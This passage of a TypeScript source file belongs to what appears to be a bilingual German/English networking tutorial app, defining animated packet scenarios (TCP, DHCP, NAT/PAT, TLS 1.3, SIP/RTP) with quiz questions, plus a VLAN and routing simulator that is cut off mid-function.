import type { LocalizedText } from '../types/core';

// ============================================================================
// 1. PACKET ANIMATOR ENGINE (TCP, DHCP DORA, NAT/PAT, TLS 1.3, VoIP SIP/RTP)
// ============================================================================

export type PacketScenarioId = 'tcp_handshake' | 'dhcp_dora' | 'nat_pat' | 'tls_13' | 'voip_sip';

export interface PacketStep {
  stepIndex: number;
  direction: 'left_to_right' | 'right_to_left' | 'bidirectional';
  fromLabel: string;
  toLabel: string;
  protocol: string;
  packetTitle: string;
  dropped?: boolean;
  clientState: string;
  serverState: string;
  summary: LocalizedText;
  headers: { field: string; value: string }[];
  natTable?: { internal: string; external: string; target: string }[];
  prediction?: {
    question: LocalizedText;
    options: LocalizedText[];
    correctIndex: number;
  };
}

export interface PacketScenario {
  id: PacketScenarioId;
  title: LocalizedText;
  leftNode: { name: string; ip: string; role: LocalizedText };
  middleNode?: { name: string; ip: string; role: LocalizedText };
  rightNode: { name: string; ip: string; role: LocalizedText };
  supportsLossToggle?: boolean;
  steps: PacketStep[];
  lossSteps?: PacketStep[];
}

export const PACKET_SCENARIOS: PacketScenario[] = [
  {
    id: 'tcp_handshake',
    title: { de: 'TCP 3-Way-Handshake & Abbau', en: 'TCP 3-Way Handshake & Teardown' },
    leftNode: { name: 'Client PC', ip: '192.168.10.21:51420', role: { de: 'Browser / Initiator', en: 'Browser / Initiator' } },
    rightNode: { name: 'Webserver', ip: '198.51.100.10:443', role: { de: 'HTTPS-Dienst', en: 'HTTPS Service' } },
    supportsLossToggle: true,
    steps: [
      {
        stepIndex: 0,
        direction: 'left_to_right',
        fromLabel: 'Client',
        toLabel: 'Server',
        protocol: 'TCP',
        packetTitle: 'SYN (Seq=1000)',
        clientState: 'SYN_SENT',
        serverState: 'LISTEN',
        summary: {
          de: 'Der Client möchte eine zuverlässige Verbindung starten und sendet ein SYN-Flag mit seiner zufälligen Start-Sequenznummer (ISN = 1000).',
          en: 'The client initiates a reliable session by sending a SYN flag with its initial sequence number (ISN = 1000).',
        },
        headers: [
          { field: 'Src Port', value: '51420 (Ephemeral)' },
          { field: 'Dst Port', value: '443 (HTTPS)' },
          { field: 'Flags', value: 'SYN = 1, ACK = 0' },
          { field: 'SEQ / ACK', value: 'SEQ = 1000 / ACK = 0' },
        ],
        prediction: {
          question: { de: 'Mit welcher Bestätigungsnummer (ACK) muss der Server jetzt antworten?', en: 'Which ACK number must the server reply with next?' },
          options: [
            { de: 'ACK = 1001 (SEQ + 1)', en: 'ACK = 1001 (SEQ + 1)' },
            { de: 'ACK = 1000 (unverändert)', en: 'ACK = 1000 (unchanged)' },
            { de: 'ACK = 443 (Zielport)', en: 'ACK = 443 (dest port)' },
          ],
          correctIndex: 0,
        },
      },
      {
        stepIndex: 1,
        direction: 'right_to_left',
        fromLabel: 'Server',
        toLabel: 'Client',
        protocol: 'TCP',
        packetTitle: 'SYN-ACK (Seq=5000, Ack=1001)',
        clientState: 'SYN_SENT',
        serverState: 'SYN_RECEIVED',
        summary: {
          de: 'Der Server bestätigt den Empfang des Client-SYN (ACK = 1000 + 1 = 1001) und schickt gleichzeitig sein eigenes SYN (SEQ = 5000).',
          en: 'The server acknowledges the client SYN (ACK = 1001) and sends its own SYN (SEQ = 5000).',
        },
        headers: [
          { field: 'Src Port', value: '443' },
          { field: 'Dst Port', value: '51420' },
          { field: 'Flags', value: 'SYN = 1, ACK = 1' },
          { field: 'SEQ / ACK', value: 'SEQ = 5000 / ACK = 1001' },
        ],
      },
      {
        stepIndex: 2,
        direction: 'left_to_right',
        fromLabel: 'Client',
        toLabel: 'Server',
        protocol: 'TCP',
        packetTitle: 'ACK (Seq=1001, Ack=5001)',
        clientState: 'ESTABLISHED',
        serverState: 'ESTABLISHED',
        summary: {
          de: 'Der Client bestätigt das Server-SYN (ACK = 5001). Beide Seiten stehen jetzt auf ESTABLISHED — Nutzdaten können fließen!',
          en: 'The client confirms the server SYN (ACK = 5001). Both sides reach ESTABLISHED and data transfer begins!',
        },
        headers: [
          { field: 'Flags', value: 'ACK = 1' },
          { field: 'SEQ / ACK', value: 'SEQ = 1001 / ACK = 5001' },
          { field: 'Window Size', value: '65535 Bytes' },
        ],
      },
      {
        stepIndex: 3,
        direction: 'bidirectional',
        fromLabel: 'Client',
        toLabel: 'Server',
        protocol: 'HTTPS / TCP',
        packetTitle: 'PSH-ACK (240 Bytes Nutzdaten)',
        clientState: 'ESTABLISHED',
        serverState: 'ESTABLISHED',
        summary: {
          de: 'Nutzdaten werden zuverlässig übertragen; die Sequenznummer steigt exakt um die gesendeten Bytes (1001 + 240 = 1241).',
          en: 'Application payload flows reliably; sequence numbers advance by exact payload byte length (1001 + 240 = 1241).',
        },
        headers: [
          { field: 'Flags', value: 'PSH = 1, ACK = 1' },
          { field: 'Payload', value: '240 Bytes (TLS Record)' },
          { field: 'Next Expected ACK', value: '1241' },
        ],
      },
      {
        stepIndex: 4,
        direction: 'left_to_right',
        fromLabel: 'Client',
        toLabel: 'Server',
        protocol: 'TCP',
        packetTitle: 'FIN-ACK → 4-Way Teardown',
        clientState: 'TIME_WAIT → CLOSED',
        serverState: 'CLOSED',
        summary: {
          de: 'Nach getaner Arbeit beendet der Client die Verbindung sauber per FIN-ACK; der Server bestätigt und schließt mit eigenem FIN-ACK.',
          en: 'When finished, the client gracefully closes via FIN-ACK; the server acknowledges and sends its own FIN-ACK.',
        },
        headers: [
          { field: 'Flags', value: 'FIN = 1, ACK = 1' },
          { field: 'Verbindungsabbau', value: '4-Wege-Handschlag (FIN/ACK, FIN/ACK)' },
          { field: 'Endzustand', value: 'CLOSED' },
        ],
      },
    ],
    lossSteps: [
      {
        stepIndex: 0,
        direction: 'left_to_right',
        fromLabel: 'Client',
        toLabel: 'Server',
        protocol: 'TCP',
        packetTitle: 'SYN (Seq=1000) — VERLOREN!',
        dropped: true,
        clientState: 'SYN_SENT (Timer läuft)',
        serverState: 'LISTEN (nichts empfangen)',
        summary: {
          de: 'Paketverlust im Netz! Das SYN-Paket erreicht den Server nicht (z. B. Firewall DROP oder Störung). Der Client startet seinen Retransmission-Timer (RTO).',
          en: 'Packet lost in transit! The SYN never reaches the server (e.g., silent firewall DROP). Client starts Retransmission Timeout (RTO).',
        },
        headers: [
          { field: 'Flags', value: 'SYN = 1' },
          { field: 'Status', value: 'DROPPED (Timeout 1,0 s)' },
          { field: 'Diagnose', value: 'Wireshark zeigt [TCP Retransmission]' },
        ],
      },
      {
        stepIndex: 1,
        direction: 'left_to_right',
        fromLabel: 'Client',
        toLabel: 'Server',
        protocol: 'TCP',
        packetTitle: 'SYN [Retransmission] (Seq=1000)',
        clientState: 'SYN_SENT',
        serverState: 'SYN_RECEIVED',
        summary: {
          de: 'Nach Ablauf des RTO sendet TCP das Paket automatisch mit identischer SEQ=1000 erneut — genau das macht TCP zuverlässig (im Gegensatz zu UDP)!',
          en: 'After RTO expires, TCP automatically resends SEQ=1000 — this automatic recovery is what makes TCP reliable unlike UDP!',
        },
        headers: [
          { field: 'Flags', value: 'SYN = 1 (Retry #1)' },
          { field: 'SEQ', value: '1000 (identisch!)' },
          { field: 'Backoff', value: 'Exponentiell (1s → 2s → 4s)' },
        ],
      },
      {
        stepIndex: 2,
        direction: 'right_to_left',
        fromLabel: 'Server',
        toLabel: 'Client',
        protocol: 'TCP',
        packetTitle: 'SYN-ACK (Seq=5000, Ack=1001)',
        clientState: 'SYN_SENT',
        serverState: 'SYN_RECEIVED',
        summary: {
          de: 'Diesmal kommt das Paket an! Der Server antwortet mit SYN-ACK und bestätigt SEQ 1000 + 1 = 1001.',
          en: 'This attempt succeeds! Server replies with SYN-ACK acknowledging 1001.',
        },
        headers: [
          { field: 'Flags', value: 'SYN = 1, ACK = 1' },
          { field: 'SEQ / ACK', value: '5000 / 1001' },
        ],
      },
      {
        stepIndex: 3,
        direction: 'left_to_right',
        fromLabel: 'Client',
        toLabel: 'Server',
        protocol: 'TCP',
        packetTitle: 'ACK (Seq=1001, Ack=5001)',
        clientState: 'ESTABLISHED',
        serverState: 'ESTABLISHED',
        summary: {
          de: 'Verbindung trotz Paketverlust gerettet! Beide Seiten sind jetzt sauber ESTABLISHED.',
          en: 'Connection recovered despite packet loss! Both peers are now ESTABLISHED.',
        },
        headers: [
          { field: 'Flags', value: 'ACK = 1' },
          { field: 'Status', value: 'ESTABLISHED' },
        ],
      },
    ],
  },
  {
    id: 'dhcp_dora',
    title: { de: 'DHCP DORA-Prozess (IP-Vergabe)', en: 'DHCP DORA Lease Process' },
    leftNode: { name: 'Neuer Laptop', ip: '0.0.0.0 → 192.168.10.55', role: { de: 'DHCP-Client (UDP 68)', en: 'DHCP Client (UDP 68)' } },
    rightNode: { name: 'DHCP-Server', ip: '192.168.10.2:67', role: { de: 'Pool .50–.200 (UDP 67)', en: 'Pool .50–.200 (UDP 67)' } },
    steps: [
      {
        stepIndex: 0,
        direction: 'left_to_right',
        fromLabel: 'Client',
        toLabel: 'Alle (Broadcast)',
        protocol: 'DHCP / UDP',
        packetTitle: 'D — DHCP DISCOVER (Broadcast)',
        clientState: 'INIT (0.0.0.0)',
        serverState: 'READY',
        summary: {
          de: 'Der Client hat noch keine IP (Quelle 0.0.0.0) und ruft per Broadcast (255.255.255.255 / FF:FF:FF:FF:FF:FF) ins lokale Subnetz: „Gibt es hier einen DHCP-Server?“',
          en: 'With no IP yet (0.0.0.0), the client broadcasts (255.255.255.255) across the LAN asking for any DHCP server.',
        },
        headers: [
          { field: 'Src / Dst IP', value: '0.0.0.0 → 255.255.255.255' },
          { field: 'UDP Ports', value: '68 (Client) → 67 (Server)' },
          { field: 'Client MAC', value: 'AA:BB:CC:11:22:33' },
        ],
        prediction: {
          question: { de: 'Welche Schicht-4-Transportprotokoll nutzt DHCP?', en: 'Which Layer-4 protocol does DHCP use?' },
          options: [
            { de: 'UDP (Ports 67 & 68)', en: 'UDP (Ports 67 & 68)' },
            { de: 'TCP (Port 80)', en: 'TCP (Port 80)' },
            { de: 'ICMP (Ping)', en: 'ICMP (Ping)' },
          ],
          correctIndex: 0,
        },
      },
      {
        stepIndex: 1,
        direction: 'right_to_left',
        fromLabel: 'DHCP-Server',
        toLabel: 'Client',
        protocol: 'DHCP / UDP',
        packetTitle: 'O — DHCP OFFER (192.168.10.55)',
        clientState: 'SELECTING',
        serverState: 'IP .55 reserviert',
        summary: {
          de: 'Der DHCP-Server bietet eine freie IP aus seinem Pool an (192.168.10.55/24) plus Subnetzmaske, Gateway und DNS-Server.',
          en: 'The DHCP server offers an available lease (192.168.10.55/24) along with subnet mask, default gateway, and DNS.',
        },
        headers: [
          { field: 'Offered IP', value: '192.168.10.55 / 255.255.255.0' },
          { field: 'Option 3 (Gateway)', value: '192.168.10.1' },
          { field: 'Option 6 (DNS)', value: '192.168.10.2' },
          { field: 'Option 51 (Lease)', value: '28.800 s (8 Stunden)' },
        ],
      },
      {
        stepIndex: 2,
        direction: 'left_to_right',
        fromLabel: 'Client',
        toLabel: 'Alle (Broadcast)',
        protocol: 'DHCP / UDP',
        packetTitle: 'R — DHCP REQUEST (Ich nehme .55!)',
        clientState: 'REQUESTING',
        serverState: 'WAIT_CONFIRM',
        summary: {
          de: 'Der Client nimmt das Angebot per Broadcast an — so erfahren eventuelle andere DHCP-Server gleichzeitig, dass sie ihre Angebote wieder freigeben können.',
          en: 'The client broadcasts acceptance so any other DHCP servers know to release their unused offers.',
        },
        headers: [
          { field: 'Requested IP', value: '192.168.10.55' },
          { field: 'Server Identifier', value: '192.168.10.2' },
          { field: 'Dst IP', value: '255.255.255.255 (Broadcast)' },
        ],
      },
      {
        stepIndex: 3,
        direction: 'right_to_left',
        fromLabel: 'DHCP-Server',
        toLabel: 'Client',
        protocol: 'DHCP / UDP',
        packetTitle: 'A — DHCP ACKNOWLEDGE (ACK)',
        clientState: 'BOUND (192.168.10.55)',
        serverState: 'LEASE ACTIVE',
        summary: {
          de: 'Verbindliche Bestätigung! Der Laptop aktiviert 192.168.10.55/24. Nach 50 % der Lease-Zeit (T1 = 4 h) fragt er direkt per Unicast nach Verlängerung.',
          en: 'Binding confirmation! The laptop configures 192.168.10.55/24. At 50% lease time (T1 = 4h) it requests renewal via Unicast.',
        },
        headers: [
          { field: 'Status', value: 'BOUND (8h Lease)' },
          { field: 'T1 Renewal (50 %)', value: 'Nach 4 Stunden (Unicast)' },
          { field: 'T2 Rebind (87,5 %)', value: 'Nach 7 Stunden (Broadcast)' },
        ],
      },
    ],
  },
  {
    id: 'nat_pat',
    title: { de: 'NAT / PAT (Port Address Translation)', en: 'NAT / PAT (Masquerading)' },
    leftNode: { name: 'Firmen-LAN', ip: '192.168.10.21 & .22', role: { de: 'Private RFC-1918 IPs', en: 'Private RFC 1918 IPs' } },
    middleNode: { name: 'NAT-Router', ip: '203.0.113.5 (WAN)', role: { de: 'PAT-Tabelle', en: 'PAT Table' } },
    rightNode: { name: 'Webserver', ip: '198.51.100.80:443', role: { de: 'Öffentliches Internet', en: 'Public Internet' } },
    steps: [
      {
        stepIndex: 0,
        direction: 'left_to_right',
        fromLabel: 'PC-A (.21)',
        toLabel: 'NAT-Router → Web',
        protocol: 'SNAT / PAT',
        packetTitle: '192.168.10.21:51420 → 203.0.113.5:40001',
        clientState: 'Privat .21:51420',
        serverState: 'Sieht 203.0.113.5:40001',
        summary: {
          de: 'Private IPs (192.168.x.x) dürfen nicht ins Internet! Der Router ersetzt Quell-IP & Port durch seine öffentliche WAN-IP + freien Port 40001 und merkt sich das in der NAT-Tabelle.',
          en: 'Private IPs are not Internet-routable. The router rewrites source IP:Port to its public WAN IP + port 40001 and logs it in the NAT table.',
        },
        headers: [
          { field: 'Vor NAT (LAN)', value: '192.168.10.21:51420 → 198.51.100.80:443' },
          { field: 'Nach NAT (WAN)', value: '203.0.113.5:40001 → 198.51.100.80:443' },
        ],
        natTable: [
          { internal: '192.168.10.21:51420', external: '203.0.113.5:40001', target: '198.51.100.80:443' },
        ],
      },
      {
        stepIndex: 1,
        direction: 'left_to_right',
        fromLabel: 'PC-B (.22)',
        toLabel: 'NAT-Router → Web',
        protocol: 'SNAT / PAT',
        packetTitle: '192.168.10.22:51420 → 203.0.113.5:40002',
        clientState: 'Privat .22:51420',
        serverState: 'Sieht 203.0.113.5:40002',
        summary: {
          de: 'Auch PC-B nutzt zufällig Quellport 51420! Dank PAT (Port-Übersetzung) vergibt der Router extern Port 40002 — so teilen sich hunderte Clients EINE öffentliche IPv4-Adresse.',
          en: 'PC-B also used source port 51420! PAT assigns distinct external port 40002 so hundreds of hosts share ONE public IPv4.',
        },
        headers: [
          { field: 'Vor NAT (LAN)', value: '192.168.10.22:51420 → 198.51.100.80:443' },
          { field: 'Nach NAT (WAN)', value: '203.0.113.5:40002 → 198.51.100.80:443' },
        ],
        natTable: [
          { internal: '192.168.10.21:51420', external: '203.0.113.5:40001', target: '198.51.100.80:443' },
          { internal: '192.168.10.22:51420', external: '203.0.113.5:40002', target: '198.51.100.80:443' },
        ],
        prediction: {
          question: { de: 'Woran erkennt der Router beim Rückpaket an 203.0.113.5, ob PC-A oder PC-B gemeint ist?', en: 'How does the router know whether a return packet belongs to PC-A or PC-B?' },
          options: [
            { de: 'Am Zielport in der NAT-Tabelle (40001 vs. 40002)', en: 'By the destination port in the NAT table (40001 vs. 40002)' },
            { de: 'An der MAC-Adresse des Webservers', en: 'By the web server MAC address' },
            { de: 'Er schickt es per Broadcast an beide', en: 'It broadcasts to both PCs' },
          ],
          correctIndex: 0,
        },
      },
      {
        stepIndex: 2,
        direction: 'right_to_left',
        fromLabel: 'Webserver',
        toLabel: 'Router → PC-B (.22)',
        protocol: 'Reverse PAT',
        packetTitle: 'Antwort an 203.0.113.5:40002 → .22:51420',
        clientState: 'PC-B empfängt Antwort',
        serverState: 'Antwort gesendet',
        summary: {
          de: 'Der Router schlägt Port 40002 in seiner NAT-Tabelle nach, schreibt das Ziel zurück auf 192.168.10.22:51420 und stellt das Paket exakt an PC-B zu!',
          en: 'The router looks up port 40002 in the NAT table, rewrites destination to 192.168.10.22:51420, and delivers cleanly to PC-B!',
        },
        headers: [
          { field: 'Eingehend (WAN)', value: '198.51.100.80:443 → 203.0.113.5:40002' },
          { field: 'Rückübersetzt (LAN)', value: '198.51.100.80:443 → 192.168.10.22:51420' },
        ],
        natTable: [
          { internal: '192.168.10.21:51420', external: '203.0.113.5:40001', target: '198.51.100.80:443' },
          { internal: '192.168.10.22:51420', external: '203.0.113.5:40002', target: '198.51.100.80:443' },
        ],
      },
    ],
  },
  {
    id: 'tls_13',
    title: { de: 'TLS 1.3 Handshake (Hybrid-HTTPS)', en: 'TLS 1.3 Handshake (Hybrid HTTPS)' },
    leftNode: { name: 'Browser', ip: 'TLS 1.3 Client', role: { de: 'Prüft X.509-Zertifikat', en: 'Verifies X.509 Cert' } },
    rightNode: { name: 'shop.firma.de', ip: 'Port 443', role: { de: 'CA-signiertes Zertifikat', en: 'CA-Signed Certificate' } },
    steps: [
      {
        stepIndex: 0,
        direction: 'left_to_right',
        fromLabel: 'Browser',
        toLabel: 'Server',
        protocol: 'TLS 1.3',
        packetTitle: 'ClientHello + ECDHE KeyShare',
        clientState: 'WAIT_SH',
        serverState: 'START',
        summary: {
          de: 'In TLS 1.3 schickt der Browser sofort seine unterstützten Cipher-Suites (z. B. AES-256-GCM) UND seinen öffentlichen Diffie-Hellman-Schlüsselanteil (spart 1 komplette Rundreise!).',
          en: 'TLS 1.3 sends supported cipher suites AND an ephemeral ECDHE key share right away, cutting handshake latency to 1-RTT!',
        },
        headers: [
          { field: 'SNI', value: 'shop.firma.de' },
          { field: 'Cipher Suite', value: 'TLS_AES_256_GCM_SHA384' },
          { field: 'Key Exchange', value: 'X25519 (ECDHE — Perfect Forward Secrecy)' },
        ],
      },
      {
        stepIndex: 1,
        direction: 'right_to_left',
        fromLabel: 'Server',
        toLabel: 'Browser',
        protocol: 'TLS 1.3',
        packetTitle: 'ServerHello + Certificate + Finished',
        clientState: 'CERT_VERIFY',
        serverState: 'CONNECTED',
        summary: {
          de: 'Der Server sendet seinen ECDHE-Anteil + sein CA-signiertes X.509-Zertifikat (mit digitaler Signatur seines Private Keys). Beide berechnen jetzt unabhängig denselben geheimen Sitzungsschlüssel!',
          en: 'Server returns its ECDHE share + CA-signed X.509 certificate. Both sides now derive the exact same symmetric session key!',
        },
        headers: [
          { field: 'Zertifikat', value: 'CN=shop.firma.de (Issuer: DigiCert CA)' },
          { field: 'Schutzziele', value: 'Authentizität + Integrität + Vertraulichkeit' },
          { field: 'PFS', value: 'Ephemere Schlüssel → alte Mitschnitte unknackbar' },
        ],
        prediction: {
          question: { de: 'Warum verschlüsselt HTTPS die eigentlichen Webseiten-Daten mit AES statt mit RSA?', en: 'Why does HTTPS encrypt actual payload data with AES instead of RSA?' },
          options: [
            { de: 'Symmetrisches AES ist tausendfach schneller als asymmetrisches RSA', en: 'Symmetric AES is orders of magnitude faster than asymmetric RSA' },
            { de: 'RSA kann nur Zahlen bis 100 verschlüsseln', en: 'RSA can only encrypt numbers up to 100' },
            { de: 'AES braucht gar keinen Schlüssel', en: 'AES needs no key at all' },
          ],
          correctIndex: 0,
        },
      },
      {
        stepIndex: 2,
        direction: 'bidirectional',
        fromLabel: 'Browser',
        toLabel: 'Server',
        protocol: 'HTTPS / AES-GCM',
        packetTitle: 'Client Finished + Verschlüsseltes HTTP/2',
        clientState: 'ENCRYPTED (AES-256-GCM)',
        serverState: 'ENCRYPTED (AES-256-GCM)',
        summary: {
          de: 'Ab jetzt laufen alle Passwörter, Cookies und HTML-Daten blitzschnell symmetrisch verschlüsselt (AES-256-GCM) und integritätsgeschützt durch den Tunnel!',
          en: 'All passwords, cookies, and web traffic now flow at wire speed protected by symmetric AES-256-GCM!',
        },
        headers: [
          { field: 'Verfahren', value: 'Hybrid: ECDHE/RSA (Handshake) + AES-GCM (Daten)' },
          { field: 'Status', value: 'Schloss-Symbol aktiv (1-RTT abgeschlossen)' },
        ],
      },
    ],
  },
  {
    id: 'voip_sip',
    title: { de: 'VoIP: SIP-Signalisierung & RTP-Sprache', en: 'VoIP: SIP Signaling & RTP Voice' },
    leftNode: { name: 'IP-Telefon A', ip: '10.20.1.10 (SIP 5060)', role: { de: 'Anrufer (PoE Class 2)', en: 'Caller (PoE Class 2)' } },
    middleNode: { name: 'SIP-PBX', ip: '10.20.1.5:5060', role: { de: 'Telefonanlage', en: 'VoIP PBX' } },
    rightNode: { name: 'IP-Telefon B', ip: '10.20.1.20', role: { de: 'Angerufener (VLAN Voice)', en: 'Callee (Voice VLAN)' } },
    steps: [
      {
        stepIndex: 0,
        direction: 'left_to_right',
        fromLabel: 'Telefon A',
        toLabel: 'PBX → Telefon B',
        protocol: 'SIP (UDP/TLS 5060/5061)',
        packetTitle: 'SIP INVITE + SDP (Codec G.711/Opus)',
        clientState: 'CALLING',
        serverState: 'RINGING',
        summary: {
          de: 'Telefon A sendet per SIP ein INVITE über die Telefonanlage (PBX). Im SDP-Anhang schlägt es Audio-Codecs und seinen RTP-Port vor.',
          en: 'Phone A sends a SIP INVITE via the PBX, including an SDP payload advertising supported audio codecs and RTP port.',
        },
        headers: [
          { field: 'Methode', value: 'INVITE sip:202@firma.local SIP/2.0' },
          { field: 'SDP Codec', value: 'G.711a (64 kbit/s) / G.722 HD' },
          { field: 'QoS DSCP', value: 'CS3 (Signalisierung)' },
        ],
      },
      {
        stepIndex: 1,
        direction: 'right_to_left',
        fromLabel: 'Telefon B',
        toLabel: 'PBX → Telefon A',
        protocol: 'SIP',
        packetTitle: '180 Ringing → 200 OK (Abgehoben!)',
        clientState: 'CONNECTING',
        serverState: 'ANSWERED',
        summary: {
          de: 'Erst meldet Telefon B „180 Ringing“ (Freizeichen), beim Abheben folgt „200 OK“ mit dem ausgewählten Codec und RTP-Zielport.',
          en: 'Phone B sends 180 Ringing while ringing, then 200 OK once picked up with its agreed codec and RTP port.',
        },
        headers: [
          { field: 'Status 1', value: '180 Ringing' },
          { field: 'Status 2', value: '200 OK (G.711a bestätigt)' },
        ],
      },
      {
        stepIndex: 2,
        direction: 'bidirectional',
        fromLabel: 'Telefon A',
        toLabel: 'Telefon B (Direkt!)',
        protocol: 'RTP / UDP (QoS EF)',
        packetTitle: 'ACK + Sprachstrom RTP (UDP 16384–32767)',
        clientState: 'IN_CALL (RTP aktiv)',
        serverState: 'IN_CALL (RTP aktiv)',
        summary: {
          de: 'Nach dem SIP ACK fließt die eigentliche Sprache direkt über RTP auf UDP (ohne Retransmissions!). QoS DSCP EF (46) priorisiert Sprache vor Downloads!',
          en: 'After SIP ACK, real-time voice flows directly via UDP/RTP (no retransmits!) prioritized by QoS DSCP EF (46)!',
        },
        headers: [
          { field: 'Sprachprotokoll', value: 'RTP / SRTP über UDP (niedrige Latenz < 150 ms)' },
          { field: 'QoS-Markierung', value: 'DSCP EF (Expedited Forwarding = 46)' },
          { field: 'Abbau', value: 'SIP BYE → 200 OK' },
        ],
      },
    ],
  },
];

export function getPacketScenario(id: PacketScenarioId): PacketScenario {
  return PACKET_SCENARIOS.find((s) => s.id === id) ?? PACKET_SCENARIOS[0];
}

export function getPacketScenarioSteps(id: PacketScenarioId, simulateLoss: boolean): PacketStep[] {
  const sc = getPacketScenario(id);
  if (simulateLoss && sc.lossSteps) return sc.lossSteps;
  return sc.steps;
}

// ============================================================================
// 2. VLAN, SWITCH & ROUTING TOPOLOGY ENGINE
// ============================================================================

export type TopologyHostId = 'pc_a' | 'pc_b' | 'pc_c' | 'pc_d';

export interface TopologyHost {
  id: TopologyHostId;
  label: string;
  ip: string;
  mac: string;
  switchId: 'sw1' | 'sw2';
  defaultVlan: 10 | 20 | 30;
}

export interface TopologyConfig {
  hostVlans: Record<TopologyHostId, 10 | 20 | 30>;
  trunkAllowedVlans: (10 | 20 | 30)[];
  interVlanRoutingEnabled: boolean;
}

export interface RoutingTableEntry {
  prefix: string;
  networkInt: number;
  prefixLen: number;
  nextHop: string;
  iface: string;
  metric: string;
}

export interface TopologySimulationResult {
  mode: 'ping' | 'broadcast';
  sourceHost: TopologyHost;
  targetHost?: TopologyHost;
  delivered: boolean;
  reachedHosts: TopologyHostId[];
  usedRouter: boolean;
  vlanTagOnTrunk: number | null;
  ttlStart: number;
  ttlEnd: number;
  hops: string[];
  macLearning: { switchId: 'sw1' | 'sw2'; mac: string; port: string; vlan: number }[];
  explanation: LocalizedText;
}

export const TOPOLOGY_HOSTS: TopologyHost[] = [
  { id: 'pc_a', label: 'PC-A (BuHa)', ip: '10.10.10.11', mac: '00:1A:2B:00:00:0A', switchId: 'sw1', defaultVlan: 10 },
  { id: 'pc_b', label: 'PC-B (BuHa)', ip: '10.10.10.12', mac: '00:1A:2B:00:00:0B', switchId: 'sw2', defaultVlan: 10 },
  { id: 'pc_c', label: 'PC-C (IT)', ip: '10.10.20.21', mac: '00:1A:2B:00:00:0C', switchId: 'sw1', defaultVlan: 20 },
  { id: 'pc_d', label: 'PC-D (Gast)', ip: '10.10.30.31', mac: '00:1A:2B:00:00:0D', switchId: 'sw2', defaultVlan: 30 },
];

export const DEFAULT_TOPOLOGY_CONFIG: TopologyConfig = {
  hostVlans: {
    pc_a: 10,
    pc_b: 10,
    pc_c: 20,
    pc_d: 30,
  },
  trunkAllowedVlans: [10, 20, 30],
  interVlanRoutingEnabled: true,
};

function ipToUint32(ip: string): number {
  const parts = ip.split('.').map(Number);
  if (parts.length !== 4 || parts.some((p) => !Number.isInteger(p) || p < 0 || p > 255)) return 0;
  return (((parts[0] << 24) >>> 0) + ((parts[1] << 16) >>> 0) + ((parts[2] << 8) >>> 0) + (parts[3] >>> 0)) >>> 0;
}

export const ROUTING_TABLE_SAMPLE: RoutingTableEntry[] = [
  { prefix: '0.0.0.0/0', networkInt: ipToUint32('0.0.0.0'), prefixLen: 0, nextHop: '203.0.113.1 (ISP)', iface: 'eth0 (WAN)', metric: 'Default Route' },
  { prefix: '10.10.0.0/16', networkInt: ipToUint32('10.10.0.0'), prefixLen: 16, nextHop: '172.16.0.2 (Core)', iface: 'eth1', metric: 'OSPF Cost 20' },
  { prefix: '10.10.20.0/24', networkInt: ipToUint32('10.10.20.0'), prefixLen: 24, nextHop: 'Direct (VLAN 20)', iface: 'eth1.20', metric: 'Connected (0)' },
  { prefix: '10.10.20.128/25', networkInt: ipToUint32('10.10.20.128'), prefixLen: 25, nextHop: '10.10.20.254 (DMZ-FW)', iface: 'eth1.20', metric: 'Static (1)' },
];

export function computeLongestPrefixMatch(destIp: string, table: RoutingTableEntry[] = ROUTING_TABLE_SAMPLE): RoutingTableEntry {
  const ipNum = ipToUint32(destIp);
  let best = table[0];
  for (const entry of table) {
    const mask = entry.prefixLen === 0 ? 0 : ((0xffffffff << (32 - entry.prefixLen)) >>> 0);
    if ((ipNum & mask) === (entry.networkInt & mask)) {
      if (entry.prefixLen > best.prefixLen) {
        best = entry;
      }
    }
  }
  return best;
}

export function simulateNetworkTraffic(
  config: TopologyConfig,
  sourceId: TopologyHostId,
  mode: 'ping' | 'broadcast',
  targetId?: TopologyHostId
): TopologySimulationResult {
  const src = TOPOLOGY_HOSTS.find((h) => h.id === sourceId) ?? TOPOLOGY_HOSTS[0];
  const srcVlan = config.hostVlans[src.id];
  const trunkAllowsSrc = config.trunkAllowedVlans.includes(srcVlan);
  const macLearning: TopologySimulationResult['macLearning'] = [
    { switchId: src.switchId, mac: src.mac, port: src.id.toUpperCase(), vlan: srcVlan },
  ];

  if (mode === 'broadcast') {
    const reached: TopologyHostId[] = [];
    for (const host of TOPOLOGY_HOSTS) {
      if (host.id === src.id) continue;
      if (config.hostVlans[host.id] !== srcVlan) continue;
      if (host.switchId === src.switchId || trunkAllowsSrc) {
        reached.push(host.id);
      }
    }
    const hops = [src.id, src.switchId];
    if (trunkAllowsSrc) {
      hops.push(src.switchId === 'sw1' ? 'sw2' : 'sw1');
    }
    for (const r of reached) hops.push(r);

    return {
      mode: 'broadcast',
      sourceHost: src,
      delivered: reached.length > 0,
      reachedHosts: reached,
      usedRouter: false,
      vlanTagOnTrunk: trunkAllowsSrc ? srcVlan : null,
      ttlStart: 64,
      ttlEnd: 64,
      hops,
      macLearning,
      explanation:
        reached.length > 0
          ? {
              de: `Broadcast-Domäne VLAN ${srcVlan}: Der ARP/Broadcast erreicht NUR Hosts in VLAN ${srcVlan} (${reached.map((r) => r.toUpperCase()).join(', ')}). Andere VLANs bleiben komplett isoliert — und der Router leitet Broadcasts NIEMALS weiter!`,
              en: `VLAN ${srcVlan} Broadcast Domain: The broadcast reaches ONLY hosts in VLAN ${srcVlan} (${reached.map((r) => r.toUpperCase()).join(', ')}). Other VLANs stay isolated and routers never forward broadcasts!`,
            }
          : {
              de: `Kein weiterer Host in VLAN ${srcVlan} erreichbar${!trunkAllowsSrc ? ` (802.1Q-Trunk blockiert VLAN ${srcVlan}!)` : ' — alle anderen Ports liegen in fremden Broadcast-Domänen!'}.`,
              en: `No other host reachable in VLAN ${srcVlan}${!trunkAllowsSrc ? ` (802.1Q trunk blocks VLAN ${srcVlan}!)` : ' — all other ports are in separate broadcast domains!'}.`,
            },
    };
  }

  const dst = TOPOLOGY_HOSTS.find((h) => h.id === targetId && h.id !== src.id) ?? TOPOLOGY_HOSTS.find((h) => h.id !== src.id)!;
  const dstVlan = config.hostVlans[dst.id];
  const sameVlan = srcVlan === dstVlan;

  // Same VLAN -> pure Layer 2 switching
  if (sameVlan) {
    if (src.switchId !== dst.switchId && !trunkAllowsSrc) {
      return {
        mode: 'ping',
        sourceHost: src,
        targetHost: dst,
        delivered: false,
        reachedHosts: [],
        usedRouter: false,
        vlanTagOnTrunk: null,
        ttlStart: 64,
        ttlEnd: 64,
        hops: [src.id, src.switchId],
        macLearning,
        explanation: {
